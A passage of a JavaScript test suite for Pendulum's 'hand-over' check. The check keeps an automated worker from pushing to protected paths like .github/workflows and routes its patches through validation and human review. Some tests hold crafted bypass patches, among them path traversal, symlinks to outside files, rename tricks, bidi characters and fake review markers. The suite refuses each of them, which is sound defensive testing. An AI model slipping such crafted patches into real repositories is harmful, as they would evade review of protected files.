// The hand-over (#226, #870): Pendulum never pushes a change to a protected path; Pendulum builds git's diff of the
// worker's hand-over directory (handover-dir.test.mjs), checks it in its mirror on exact blobs (checkHandover, here, on
// patches in git's own form) and publishes git's own diff of the result in its comment on the issue, and a person
// applies it with `pendulum handover <issue>`, reading it before `--push`. Real git for the checks and the command;
// GitHub's data as plain values.
import "./temp.mjs";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { branchSettings, stageChanges } from "../scripts/lib/checkout.mjs";
import { serverBase } from "../scripts/lib/lfs.mjs";
import { handoverOrder } from "../scripts/lib/owed.mjs";
import { exec } from "../scripts/lib/proc.mjs";
import { logTo } from "../scripts/lib/inputs.mjs";
import { PENDULUM_PROTECTED, awaitedExit, decideExit, exitValidation, parseExitRecord, protectedPaths } from "../scripts/lib/logic.mjs";
import { proofFacts, proofWays } from "../scripts/lib/proofs.mjs";
import { HANDOVER_LABEL, carriesHandover, closedHarnessText, entriesProblem, handoverLine, handoverMarker, handoverName, handoverOf, handoverText, handoverValidated, patchFiles, patchTextProblem, plannedHandovers, rawEntries, shellQuote, validationOf, withoutHandoverLine } from "../scripts/lib/handover.mjs";
import { OUT_FILES, appliedFrom, carriedHandover, finishHandover, refusedExit, handoverExit, handoverChecker, handoverKept, handoverLabel, handoverOutcome, inFiles, parsePrText, prFooter, prPublication, prTextOf, upFrontText } from "../scripts/lib/handoff.mjs";
import { applyHandover, gitFailure, handoverPrBody, handoverVerdict, prCreated } from "../scripts/local.mjs";
import { checkHandover, openOutbox } from "../scripts/lib/outbox.mjs";
import { awaitedAsk, awaitedQuestion, awaitedWay, configureGit, fixClosingText, handoverAwaited, unchangedBlock, validationLoop } from "../scripts/lib/session.mjs";
import { workExitSteps } from "../scripts/worker.mjs";
import { preReviewExit, reviewExitSteps } from "../scripts/review.mjs";
import { inOrder, refusal, stepsOf } from "./fixtures/steps.mjs";

const quiet = { GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
const env = { ...process.env, ...quiet };
const git = (cwd, ...a) => execFileSync("git", ["-C", cwd, ...a], { encoding: "utf8", env }).trim();
const BOT = "acme-pendulum[bot]";

/** An origin whose main has a workflow and an app file, and a clone on pendulum/7 with a workflow change made and git's patch of it. */
function repos() {
  const root = mkdtempSync(join(tmpdir(), "pendulum-handover-"));
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  mkdirSync(join(work, ".github", "workflows"), { recursive: true });
  writeFileSync(join(work, ".github", "workflows", "ci.yml"), "name: ci\non: push\n");
  writeFileSync(join(work, "app.txt"), "v1\n");
  git(work, "add", ".");
  git(work, "commit", "-q", "-m", "base");
  git(work, "push", "-q", "origin", "HEAD:main");
  git(work, "checkout", "-q", "-b", "pendulum/7");
  // A workflow change made in the tree, git's own diff of it, the tree put back (.github/workflows/ is writable here;
  // pendulum-deliver-pr's way, a copy of HEAD's files outside the checkout, is protectedRepos).
  writeFileSync(join(work, ".github", "workflows", "ci.yml"), "name: ci\non: [push, pull_request]\n");
  writeFileSync(join(work, ".github", "workflows", "release.yml"), "name: release\non: workflow_dispatch\n");
  git(work, "add", "--intent-to-add", "--", ".github/workflows");
  const patch = execFileSync("git", ["-C", work, "diff", "--full-index", "HEAD", "--", ".github/workflows"], { encoding: "utf8", env });
  git(work, "reset", "-q", "--", ".github/workflows");
  git(work, "checkout", "HEAD", "--", ".github/workflows");
  git(work, "clean", "-qfd", "--", ".github/workflows");
  return { root, origin, work, patch };
}

const openBox = (r) => openOutbox({ branch: "pendulum/7", defaultBranch: "main", checkout: r.work, remote: r.origin, agentEnv: env, protectedList: [".github/"], base: r.root });
// git's full blob id of `text`, as git's `index` lines carry it.
const blobId = (text) => execFileSync("git", ["hash-object", "--stdin"], { input: text, encoding: "utf8", env }).trim();
const ci = (from, to) => `diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\nindex ${blobId(`name: ci\n${from}\n`)}..${blobId(`name: ci\n${to}\n`)} 100644\n--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1,2 +1,2 @@\n name: ci\n-${from}\n+${to}\n`;
const RECIPE = /Pendulum reads only git's own diff$/;

test("#963: a protected path named in passing needs no hand-over; only a Needs-Handover line does", () => {
  assert.deepEqual(plannedHandovers("Do not touch .github/workflows/ci.yml; fix src/a.ts only.", PENDULUM_PROTECTED), []);
});

test("hand-over: the protected paths a plan's Needs-Handover lines name", () => {
  const plan = "## Checklist\n1. Needs-Handover: `.github/workflows/release.yml` builds and attests\n- **Needs-Handover:** .github/workflows/ci.yml, the macOS leg\nNeeds-Handover: none\nNeeds-Handover: src/ci.yml\nNeeds-Handover: .github/workflows/[x](https://e.example).yml\nNeeds-Handover: .github/workflows/../../evil.yml\n```\nNeeds-Handover: .github/workflows/fenced.yml\n```\n";
  assert.deepEqual(plannedHandovers(plan, PENDULUM_PROTECTED), [".github/workflows/release.yml", ".github/workflows/ci.yml"]);
  for (const bad of [".github/workflows/a b.yml", ".github/workflows/a`b.yml", ".github/workflows/../x.yml", ".github/workflows//x.yml", ".github/workflows/a\u202e.yml", ".github/workflows/", ""]) assert.equal(handoverName(bad), false, bad);
  assert.equal(handoverName(".github/workflows/sub/ci-2.yml"), true);
});

test("hand-over: what a patch's text and git's read-back of its changes may carry", () => {
  assert.equal(patchTextProblem(ci("on: push", "on: pull_request")), "");
  assert.match(patchTextProblem(ci("on: push", "on: pull_request\u202e")), /control or format character/);
  assert.match(patchTextProblem(ci("on: push", "on: pull\u200brequest")), /control or format character/);
  assert.match(patchTextProblem(ci("on: push", "on: pull_request\r")), /control or format character/);
  assert.match(patchTextProblem(ci("on: push", "# <!-- pendulum:7:review -->")), /HTML comment opener/);
  assert.match(patchTextProblem(`${ci("a", "b")}Binary files a/x and b/x differ\n`), /binary/);
  assert.match(patchTextProblem(ci("a", "b") + "+x\n".repeat(16_000)), /over 30000/);
  const raw = (oldMode, newMode, status, path) => `:${oldMode} ${newMode} ${"0".repeat(40)} ${"1".repeat(40)} ${status}\0${path}\0`;
  assert.equal(entriesProblem(rawEntries(raw("100644", "100755", "M", ".github/workflows/ci.yml") + raw("000000", "100644", "A", ".github/workflows/new.yml") + raw("100644", "000000", "D", ".github/workflows/old.yml")), PENDULUM_PROTECTED), "");
  assert.match(entriesProblem(rawEntries(raw("000000", "120000", "A", ".github/workflows/link.yml")), PENDULUM_PROTECTED), /other than a regular file's \(mode 000000 to 120000/);
  assert.match(entriesProblem(rawEntries(raw("000000", "160000", "A", ".github/workflows/sub")), PENDULUM_PROTECTED), /no symlink, submodule or type change/);
  assert.match(entriesProblem(rawEntries(raw("100644", "120000", "T", ".github/workflows/ci.yml")), PENDULUM_PROTECTED), /type change/);
  assert.match(entriesProblem(rawEntries(raw("100644", "000000", "D", "app.txt") + raw("000000", "100644", "A", ".github/workflows/x.yml")), PENDULUM_PROTECTED), /changes 1 file\(s\) outside the protected paths \(commit those\)/);
  assert.match(entriesProblem(rawEntries(raw("000000", "100644", "A", ".github/workflows/[x](https://e.example).yml")), PENDULUM_PROTECTED), /characters other than letters/);
  assert.match(entriesProblem([], PENDULUM_PROTECTED), /changes no file/);
  assert.match(entriesProblem(null, PENDULUM_PROTECTED), /could not be read back/);
});

test("hand-over: Pendulum applies the worker's patch and publishes git's own diff of the result, never the worker's text", async () => {
  const r = repos();
  writeFileSync(join(r.work, "app.txt"), "v2\n");
  git(r.work, "commit", "-qam", "work");
  const box = await openBox(r);
  assert.equal(await box.push(), true, box.error);
  const ok = await box.handover(r.patch);
  assert.equal(ok.ok, true, ok.problem);
  assert.deepEqual(ok.files, [".github/workflows/ci.yml", ".github/workflows/release.yml"]);
  assert.deepEqual(patchFiles(ok.patch), ok.files);
  // Only git's own form is read: junk around it, or no index lines, is refused, never guessed.
  assert.match((await box.handover(`Why: the macOS leg.\n${r.patch}`)).problem, RECIPE);
  assert.match((await box.handover(r.patch.replace(/^index .*\n/gm, ""))).problem, RECIPE);
  // A section that does not fit the pre-image its own index line names is refused.
  assert.match((await box.handover(r.patch.replace("-on: push", "-on: schedule"))).problem, /^does not apply to its own pre-image of \.github\/workflows\/ci\.yml; Pendulum reads only git's own diff/);
  // With nothing pushed, the default branch's tree is the one it must apply to.
  const fresh = repos();
  assert.equal((await (await openBox(fresh)).handover(fresh.patch)).ok, true);
});

test("hand-over: every crafted bypass is refused in Pendulum's mirror (rename or copy from outside, symlink and submodule modes however written, a name that carries markdown, a bidi character)", async () => {
  const r = repos();
  const box = await openBox(r);
  const refused = async (patch, why) => {
    const got = await box.handover(patch);
    assert.equal(got.ok, false, `accepted: ${patch.slice(0, 120)}`);
    assert.match(got.problem, why);
  };
  await refused("diff --git a/app.txt b/.github/workflows/x.yml\nsimilarity index 100%\nrename from app.txt\nrename to .github/workflows/x.yml\n", /renames or copies/);
  await refused("diff --git a/app.txt b/.github/workflows/x.yml\nsimilarity index 100%\ncopy from app.txt\ncopy to .github/workflows/x.yml\n", /renames or copies/);
  await refused("diff --git a/.github/workflows/ci.yml b/ci.yml\nsimilarity index 100%\nrename from .github/workflows/ci.yml\nrename to ci.yml\n", /renames or copies/);
  const link = (mode) => `diff --git a/.github/workflows/l.yml b/.github/workflows/l.yml\nnew file mode ${mode}\n--- /dev/null\n+++ b/.github/workflows/l.yml\n@@ -0,0 +1 @@\n+../../app.txt\n\\ No newline at end of file\n`;
  for (const mode of ["120000", "120000 ", "0120000"]) await refused(link(mode), /symlink, submodule or type change|is no patch git can read|does not apply|Pendulum reads only git's own diff/);
  await refused(`diff --git a/.github/workflows/sub b/.github/workflows/sub\nnew file mode 160000\nindex 0000000..${"a".repeat(40)}\n--- /dev/null\n+++ b/.github/workflows/sub\n@@ -0,0 +1 @@\n+Subproject commit ${"a".repeat(40)}\n`, /symlink, submodule or type change|is no patch git can read|does not apply|Pendulum reads only git's own diff/);
  await refused(`diff --git a/.github/workflows/sub b/.github/workflows/sub\nnew file mode 0160000\nindex 0000000..${"a".repeat(40)}\n--- /dev/null\n+++ b/.github/workflows/sub\n@@ -0,0 +1 @@\n+Subproject commit ${"a".repeat(40)}\n`, /symlink, submodule or type change|is no patch git can read|does not apply|Pendulum reads only git's own diff/);
  await refused("diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\nold mode 100644\nnew mode 120000\n", /symlink, submodule or type change|is no patch git can read|does not apply|Pendulum reads only git's own diff/);
  const named = "diff --git a/.github/workflows/[x](https:/e.example).yml b/.github/workflows/[x](https:/e.example).yml\nnew file mode 100644\n--- /dev/null\n+++ b/.github/workflows/[x](https:/e.example).yml\n@@ -0,0 +1 @@\n+name: x\n";
  await refused(named, /characters other than letters/);
  await refused(r.patch.replace("name: release", "name: re\u202elease"), /control or format character/);
  await refused(`${r.patch}diff --git a/app.txt b/app.txt\n--- a/app.txt\n+++ b/app.txt\n@@ -1 +1 @@\n-v1\n+v3\n`, /outside the protected paths \(commit those\)/);
});

test("hand-over: any file under .github/ goes through it, an issue form beside a workflow, while a symlink there and a file outside .github/ are still refused (#691)", async () => {
  const r = repos();
  const box = await openBox(r);
  const form = `diff --git a/.github/ISSUE_TEMPLATE/bug.yml b/.github/ISSUE_TEMPLATE/bug.yml\nnew file mode 100644\nindex ${"0".repeat(40)}..${blobId("name: Bug\n")}\n--- /dev/null\n+++ b/.github/ISSUE_TEMPLATE/bug.yml\n@@ -0,0 +1 @@\n+name: Bug\n`;
  const got = await box.handover(`${r.patch}${form}`);
  assert.equal(got.ok, true, got.problem);
  assert.deepEqual(got.files, [".github/ISSUE_TEMPLATE/bug.yml", ".github/workflows/ci.yml", ".github/workflows/release.yml"]);
  assert.deepEqual(patchFiles(got.patch), got.files);
  const link = "diff --git a/.github/CODEOWNERS b/.github/CODEOWNERS\nnew file mode 120000\n--- /dev/null\n+++ b/.github/CODEOWNERS\n@@ -0,0 +1 @@\n+../app.txt\n\\ No newline at end of file\n";
  assert.equal((await box.handover(link)).ok, false);
  assert.match((await box.handover(`${form}diff --git a/app.txt b/app.txt\n--- a/app.txt\n+++ b/app.txt\n@@ -1 +1 @@\n-v1\n+v3\n`)).problem, /outside the protected paths \(commit those\)/);
});

/**
 * An origin whose main holds `files` ({path: text}), and a clone on pendulum/7 that commits app.txt's change; `edit`
 * ({path: text, or null to delete}) made the worker's way for protected paths (pendulum-deliver-pr reference): in a copy
 * of HEAD's files outside the checkout, git's own diff of the copy.
 */
// A file as a test sets it: null deletes it, a Buffer is its bytes, {text, x: true} an executable one, {link} a symlink.
function put(dir, f, v) {
  rmSync(join(dir, f), { force: true });
  if (v === null) return;
  mkdirSync(join(dir, f, ".."), { recursive: true });
  if (typeof v === "object" && !Buffer.isBuffer(v) && v.link) return symlinkSync(v.link, join(dir, f));
  writeFileSync(join(dir, f), typeof v === "string" || Buffer.isBuffer(v) ? v : v.text);
  chmodSync(join(dir, f), v.x ? 0o755 : 0o644);
}

function protectedRepos(files, edit, diffArgs = ["--full-index"]) {
  const root = mkdtempSync(join(tmpdir(), "pendulum-handover-"));
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  for (const [f, text] of Object.entries({ ...files, "app.txt": "v1\n" })) put(work, f, text);
  git(work, "add", ".");
  git(work, "commit", "-q", "-m", "base");
  git(work, "push", "-q", "origin", "HEAD:main");
  git(work, "checkout", "-q", "-b", "pendulum/7");
  writeFileSync(join(work, "app.txt"), "v2\n");
  git(work, "commit", "-qam", "work");
  // git's own diff of a copy of HEAD's files for the paths, staged as HEAD holds them, then checked out and edited.
  const copy = mkdtempSync(join(root, "copy-"));
  const have = Object.keys(edit).filter((f) => Object.hasOwn(files, f));
  git(copy, "init", "-q");
  writeFileSync(join(copy, ".git", "objects", "info", "alternates"), `${git(work, "rev-parse", "--path-format=absolute", "--git-path", "objects")}\n`);
  if (have.length) execFileSync("git", ["-C", copy, "update-index", "--index-info"], { input: execFileSync("git", ["-C", work, "ls-tree", "-r", "HEAD", "--", ...have], { env }), env });
  git(copy, "checkout-index", "-a");
  git(copy, "commit", "-q", "--allow-empty", "-m", "HEAD");
  for (const [f, text] of Object.entries(edit)) put(copy, f, text);
  git(copy, "add", "-A");
  const patch = execFileSync("git", ["-C", copy, "diff", "--cached", "--no-renames", ...diffArgs], { encoding: "utf8", env });
  return { root, origin, work, patch };
}

test("hand-over: a worker's edits under .agents/skills/, .github/workflows/ and a repository's added protected path go in the hand-over and in no PR diff, and applying it reproduces them (#870)", async () => {
  const skill = ".agents/skills/review/SKILL.md";
  const edit = { [skill]: "# review\nRead the diff twice.\n", ".github/workflows/ci.yml": "name: ci\non: [push, pull_request]\n", "tools/gen.sh": null };
  const r = protectedRepos({ [skill]: "# review\n", ".github/workflows/ci.yml": "name: ci\non: push\n", "tools/gen.sh": "echo gen\n" }, edit);
  const protectedList = protectedPaths(["/tools/gen.sh"]);
  const box = await openOutbox({ branch: "pendulum/7", defaultBranch: "main", checkout: r.work, remote: r.origin, agentEnv: env, protectedList, base: r.root });
  assert.equal(await box.push(), true, box.error);
  assert.equal(execFileSync("git", ["-C", r.origin, "diff", "--name-only", "main", "pendulum/7"], { encoding: "utf8" }), "app.txt\n", "the PR's diff holds no protected path");
  const got = await box.handover(r.patch);
  assert.equal(got.ok, true, got.problem);
  assert.deepEqual(got.files, [skill, ".github/workflows/ci.yml", "tools/gen.sh"]);
  // `pendulum handover` pushes them all, on its branch from main, as the worker made them.
  const person = join(r.root, "person");
  execFileSync("git", ["clone", "-q", r.origin, person], { env });
  const apply = (push) => applyHandover({ dir: person, issue: 7, repoFull: "acme/app", trusted: { patch: got.patch, who: "t", url: "" }, defaultBranch: "main", protectedList, push, env });
  assert.equal((await apply(false)).why, undefined);
  const { steps, why } = await apply(true);
  assert.equal(why, undefined, why);
  execFileSync(steps[0][0], steps[0][1], { env });
  assert.equal(git(r.origin, "diff", "--name-only", "main", "pendulum-handover/7"), `${skill}\n.github/workflows/ci.yml\ntools/gen.sh`);
  for (const [f, text] of Object.entries(edit)) assert.equal(text === null ? null : execFileSync("git", ["-C", r.origin, "show", `pendulum-handover/7:${f}`], { encoding: "utf8" }), text);
  assert.throws(() => git(r.origin, "cat-file", "-e", "pendulum-handover/7:tools/gen.sh"));
});

test("hand-over: an edit to a protected path that matches HEAD is no hand-over: none from the checker, so no label and no comment (#870)", async () => {
  const skill = ".agents/skills/review/SKILL.md";
  // The worker's patch, made before the same edit to the skill landed on main.
  const made = protectedRepos({ [skill]: "# review\n", ".github/workflows/ci.yml": "name: ci\non: push\n" }, { [skill]: "# review\nRead the diff twice.\n", ".github/workflows/ci.yml": "name: ci\non: [push, pull_request]\n" });
  git(made.work, "checkout", "-q", "main");
  put(made.work, skill, "# review\nRead the diff twice.\n");
  git(made.work, "commit", "-qam", "the skill lands");
  git(made.work, "push", "-q", "origin", "HEAD:main");
  const box = await openOutbox({ branch: "pendulum/8", defaultBranch: "main", checkout: made.work, remote: made.origin, agentEnv: env, protectedList: PENDULUM_PROTECTED, base: made.root });
  const onlySkill = made.patch.slice(0, made.patch.indexOf("diff --git a/.github/"));
  noHandover(await box.handover(onlySkill));
  const c = handoverChecker(() => onlySkill, box);
  assert.equal(await c.now(), "");
  assert.equal(c.refused(), "");
  assert.equal(carriedHandover("", null), null);
  assert.equal(handoverLabel({ handover: "", current: null, applied: false, posted: null }), undefined, "no label, no comment");
  // Beside a change main lacks, only that one is handed over.
  const mixed = await box.handover(made.patch);
  assert.equal(mixed.ok, true, mixed.problem);
  assert.deepEqual(mixed.files, [".github/workflows/ci.yml"]);
  assert.doesNotMatch(mixed.patch, /\.agents\//);
});

// A check's result that is no hand-over: nothing to publish (its `tree` is the target's own).
const noHandover = (got) => assert.deepEqual([got.ok, got.patch, got.files, got.problem], [true, "", [], undefined]);

// The worker's patch from `base` to `edit` (`mutate`d, as a hand-edit would), checked in Pendulum's mirror once main has
// moved from `base` to `target`.
async function mainMoved(base, edit, target = {}, diffArgs, mutate = (p) => p) {
  const r = protectedRepos(base, edit, diffArgs);
  git(r.work, "checkout", "-q", "main");
  for (const [f, v] of Object.entries(target)) put(r.work, f, v);
  git(r.work, "add", "-A");
  git(r.work, "commit", "-q", "--allow-empty", "-m", "main moves");
  git(r.work, "push", "-q", "origin", "HEAD:main");
  const box = await openOutbox({ branch: "pendulum/9", defaultBranch: "main", checkout: r.work, remote: r.origin, agentEnv: env, protectedList: PENDULUM_PROTECTED, base: r.root });
  const patch = mutate(r.patch);
  return { box, got: await box.handover(patch), patch, main: git(r.work, "rev-parse", "HEAD"), work: r.work };
}
// A refusal that names the commit whose change it met (#1181): main's move, never the branch.
// The file `f` once a person applies the published patch on main as mainMoved left it (git apply, in its clone).
const onMain = (m, f) => {
  execFileSync("git", ["-C", m.work, "apply", "-"], { input: m.got.patch, env });
  return readFileSync(join(m.work, f), "utf8");
};
const metMain = (m) => assert.deepEqual([m.got.ok, m.got.commits], [false, [m.main]], m.got.problem);

test("hand-over: the patch goes onto main by git's three-way merge: a change main has drops out, one it lacks is handed over, a clash is refused; never a silent drop (#870)", async () => {
  const check = mainMoved;
  const f = ".github/scripts/gen.sh";
  const y = ".github/workflows/ci.yml";
  const handed = (got, files = [y]) => {
    assert.equal(got.ok, true, got.problem);
    assert.deepEqual(got.files, files);
  };
  // A mode alone: handed over until main has it.
  handed((await check({ [f]: "echo\n" }, { [f]: { text: "echo\n", x: true } })).got, [f]);
  noHandover((await check({ [f]: "echo\n" }, { [f]: { text: "echo\n", x: true } }, { [f]: { text: "echo\n", x: true } })).got);
  // A (review): a new executable file main has as 100644 is a creation main made otherwise: refused, never dropped.
  metMain(await check({}, { [f]: { text: "echo\n", x: true } }, { [f]: "echo\n" }));
  // A new file and a deletion main lacks are handed over; one main has is refused, never dropped.
  handed((await check({}, { [y]: "on: push\n" })).got);
  handed((await check({ [y]: "on: push\n" }, { [y]: null })).got);
  // A creation or deletion main has is none (a pass sending the patch again after a person applied it): main holds
  // exactly what git makes of the section, or no file.
  noHandover((await check({}, { [y]: "on: push\n" }, { [y]: "on: push\n" })).got);
  noHandover((await check({ [y]: "on: push\n" }, { [y]: null }, { [y]: null })).got);
  // The same path with other content on main is no landing (F3, single-section form).
  metMain(await check({}, { [y]: "on: push\n" }, { [y]: "on: pull_request\n" }));
  // An edit to a file main deleted, and a deletion of a file main changed, clash.
  metMain(await check({ [y]: "on: push\n" }, { [y]: "on: [push]\n" }, { [y]: null }));
  metMain(await check({ [y]: "on: push\n" }, { [y]: null }, { [y]: "on: [push]\n" }));
  // One landed creation beside an edit main lacks: only the edit is handed over.
  const mixedWhole = (await check({ [y]: "on: push\n" }, { [y]: "on: [push, pull_request]\n", [f]: "echo\n" }, { [f]: "echo\n" })).got;
  handed(mixedWhole, [y]);
  assert.doesNotMatch(mixedWhole.patch, /gen\.sh/);
  // B (review): twin jobs, the change to job b when job a already has the line.
  const job = (n, cache, at = "") => `  ${n}:\n    steps:\n      - uses: checkout\n      - uses: setup-node${at}\n${cache ? "        cache: true\n" : ""}      - run: npm ci\n      - run: npm test\n`;
  const wf = (a, b, at) => `name: ci\non: push\njobs:\n${job("a", a)}${job("b", b, at)}`;
  const twin = await check({ [y]: wf(true, false) }, { [y]: wf(true, true) });
  handed(twin.got);
  assert.deepEqual(await twin.box.handover(twin.got.patch), twin.got, "the published patch, checked again, is the same hand-over");
  assert.match(twin.got.patch, /^index [0-9a-f]{40}\.\.[0-9a-f]{40} 100644$/m, "full blob ids, so a clone finds the pre-image");
  // main changed a line far from the patch's: both kept.
  const far = (await check({ [y]: wf(false, false) }, { [y]: wf(false, true) }, { [y]: wf(false, false).replace("name: ci", "name: build") })).got;
  handed(far);
  assert.doesNotMatch(far.patch, /^-name: build$/m, "main's change is kept, not reverted");
  noHandover((await check({ [y]: wf(true, false) }, { [y]: wf(true, true) }, { [y]: wf(true, true) })).got);
  // main changed the line the patch adds one after (#1181): the changes touch, never overlap, so both are kept.
  const touching = await check({ [y]: wf(true, false) }, { [y]: wf(true, true) }, { [y]: wf(true, false, "@v4") });
  handed(touching.got);
  assert.equal(onMain(touching, y), wf(true, true, "@v4"));
  // A line added in a run of the same lines, and in a run longer than any context: landed or not, as main has it.
  for (const n of [10, 45]) {
    handed((await check({ [y]: "x\n".repeat(n) }, { [y]: "x\n".repeat(n + 1) })).got);
    noHandover((await check({ [y]: "x\n".repeat(n) }, { [y]: "x\n".repeat(n + 1) }, { [y]: "x\n".repeat(n + 1) })).got);
  }
});

test("hand-over: what a file becomes is git's application of its section, never its `index` line: a hand-edited creation main has in its first form is refused (D1) (#870)", async () => {
  const n = ".github/workflows/new.yml";
  const m = await mainMoved({}, { [n]: "on: push\njobs: {}\n" }, { [n]: "on: push\njobs: {}\n" }, undefined, (p) => p.replace("+jobs: {}\n", "+jobs: {build: {}}\n"));
  metMain(m);
});

test("hand-over: only git's own form is read: a path in two sections, no or abbreviated `index` ids, a pre-image not here or that the section does not fit, each refused by name (#870)", async () => {
  const y = ".github/workflows/ci.yml";
  const n = ".github/workflows/new.yml";
  const refused = async (problem, ...args) => assert.match((await mainMoved(...args)).got.problem, problem);
  const twice = (f) => new RegExp(`^names ${f.replaceAll(".", "\\.")} in more than one section; Pendulum reads only git's own diff`);
  // F1, D2, F3: a path named twice (changed twice, created then changed, created then deleted).
  const again = (from, to) => (p) => p + protectedRepos(from, to).patch;
  await refused(twice(y), { [y]: "a\n" }, { [y]: "b\n" }, {}, undefined, again({ [y]: "b\n" }, { [y]: "c\n" }));
  await refused(twice(n), {}, { [n]: "x\n" }, { [n]: "x\n" }, undefined, again({ [n]: "x\n" }, { [n]: "y\n" }));
  await refused(twice(n), {}, { [n]: "x\n" }, { [n]: "other\n" }, undefined, again({ [n]: "x\n" }, { [n]: null }));
  // D4: no `index` line (x-run and twin jobs, landed), or git's abbreviated ids.
  const noIndex = /^has no full `index` line for \.github\/workflows\/ci\.yml; Pendulum reads only git's own diff/;
  await refused(noIndex, { [y]: "x\n".repeat(10) }, { [y]: "x\n".repeat(11) }, { [y]: "x\n".repeat(11) }, undefined, (p) => p.replace(/^index .*\n/gm, ""));
  await refused(noIndex, { [y]: "a:\n  s\nb:\n  s\n" }, { [y]: "a:\n  s\nb:\n  c\n  s\n" }, {}, []);
  // A pre-image this repository lacks (a shallow clone), or one it has that the section does not fit (F2).
  await refused(/^starts \.github\/workflows\/ci\.yml from blob e{12}, which this repository does not have/, { [y]: "on: push\n" }, { [y]: "on: [push]\n" }, {}, undefined, (p) => p.replace(/^index [0-9a-f]+\.\./m, `index ${"e".repeat(40)}..`));
  await refused(/^does not apply to its own pre-image of \.github\/workflows\/ci\.yml; Pendulum reads only git's own diff/, { [y]: "x\n".repeat(10), ".github/other": "zzz\n" }, { [y]: "x\n".repeat(11) }, { [y]: "x\n".repeat(11) }, undefined, (p) => p.replace(/^index [0-9a-f]+\.\./m, `index ${blobId("zzz\n")}..`));
});

test("hand-over: no .gitattributes merge driver steers the check, in a person's clone: `merge=ours` there still hands the change over (#870)", async () => {
  const y = ".github/workflows/ci.yml";
  const lines = (at = {}) => Array.from({ length: 30 }, (_, k) => at[k] ?? `step ${k}`).join("\n") + "\n";
  const r = protectedRepos({ [y]: lines(), ".gitattributes": ".github/** merge=ours\n" }, { [y]: lines({ 5: "step 5, cached" }) });
  git(r.work, "checkout", "-q", "main");
  put(r.work, y, lines({ 25: "step 25, on main" }));
  git(r.work, "commit", "-qam", "main moves");
  git(r.work, "config", "merge.ours.driver", "true");
  const run = async (args, o = {}) => {
    try {
      return { code: 0, stdout: execFileSync("git", ["-C", r.work, ...args], { encoding: "utf8", env: o.env ?? env, input: o.input, stdio: ["pipe", "pipe", "pipe"] }), stderr: "" };
    } catch (e) {
      return { code: e.status ?? 1, stdout: String(e.stdout ?? ""), stderr: String(e.stderr ?? "") };
    }
  };
  run.env = () => env;
  const checked = () => checkHandover(run, { patch: r.patch, tree: "main", index: join(r.root, "check.index"), against: "main", protectedList: PENDULUM_PROTECTED });
  const handedOver = async () => {
    const got = await checked();
    assert.equal(got.ok, true, got.problem);
    assert.match(got.patch, /^\+step 5, cached$/m);
    assert.doesNotMatch(got.patch, /step 25/);
  };
  await handedOver();
  // F4: nor the clone's info/attributes, its attributes file or merge.default, nor its apply settings.
  writeFileSync(join(r.work, ".git", "info", "attributes"), "* merge=ours -merge\n");
  writeFileSync(join(r.root, "attrs"), "* merge=ours\n");
  git(r.work, "config", "core.attributesFile", join(r.root, "attrs"));
  git(r.work, "config", "merge.default", "ours");
  git(r.work, "config", "apply.whitespace", "fix");
  await handedOver();
  // Main's own change on the patch's line still clashes, whatever drivers the clone names.
  put(r.work, y, lines({ 5: "step 5, main's", 25: "step 25, on main" }));
  git(r.work, "commit", "-qm", "main takes line 5", "--", y);
  assert.deepEqual((await checked()).commits, [git(r.work, "rev-parse", "HEAD")]);
});

test("hand-over: GitHub's head of pendulum/<issue> is that exact ref, never one whose name ends in it (#870)", async () => {
  const r = protectedRepos({}, {});
  git(r.origin, "update-ref", "refs/heads/a/refs/heads/pendulum/7", git(r.origin, "rev-parse", "main"));
  const box = await openOutbox({ branch: "pendulum/7", defaultBranch: "main", checkout: r.work, remote: r.origin, agentEnv: env, protectedList: PENDULUM_PROTECTED, base: r.root });
  assert.equal(box.expected(), "", "no pendulum/7 on GitHub");
});

test("hand-over: a handover.patch made before main changed the same file merges with main's change or is refused, never a silent revert (#870)", async () => {
  const y = ".github/workflows/ci.yml";
  const lines = (n, at = {}) => Array.from({ length: n }, (_, k) => at[k] ?? `step ${k}`).join("\n") + "\n";
  // The worker's patch changes line 1 of the workflow; main then changed line 10, or line 1 itself.
  const merged = (await mainMoved({ [y]: lines(12) }, { [y]: lines(12, { 1: "step 1, cached" }) }, { [y]: lines(12, { 10: "step 10, on main" }) })).got;
  assert.equal(merged.ok, true, merged.problem);
  assert.match(merged.patch, /^\+step 1, cached$/m);
  assert.doesNotMatch(merged.patch, /^-step 10, on main$/m, "main's change is kept");
  metMain(await mainMoved({ [y]: lines(12) }, { [y]: lines(12, { 1: "step 1, cached" }) }, { [y]: lines(12, { 1: "step 1, on main" }) }));
});

test("hand-over: one made before main edited the next line is regenerated on main and applies; one main truly conflicts with names main's commit; an open hand-over PR carrying it is not posted again (#1181)", async () => {
  const y = ".github/workflows/x.yml";
  const lines = (at = {}) => Array.from({ length: 12 }, (_, k) => at[k] ?? `step ${k}`).join("\n") + "\n";
  // The hand-over edits line 1; another PR then merged an edit to line 2 of the same file.
  const next = await mainMoved({ [y]: lines() }, { [y]: lines({ 1: "step 1, handed over" }) }, { [y]: lines({ 2: "step 2, merged" }) });
  assert.equal(next.got.ok, true, next.got.problem);
  assert.equal(onMain(next, y), lines({ 1: "step 1, handed over", 2: "step 2, merged" }));
  // Both added a job at the same place: which goes first is no one's to guess, so it Blocks, naming main's commit.
  metMain(await mainMoved({ [y]: lines() }, { [y]: lines({ 5: "step 5\nhanded-over job" }) }, { [y]: lines({ 5: "step 5\nmain's job" }) }));
  // pendulum-handover/9 is open with exactly the regenerated change: named, not posted again, no Block.
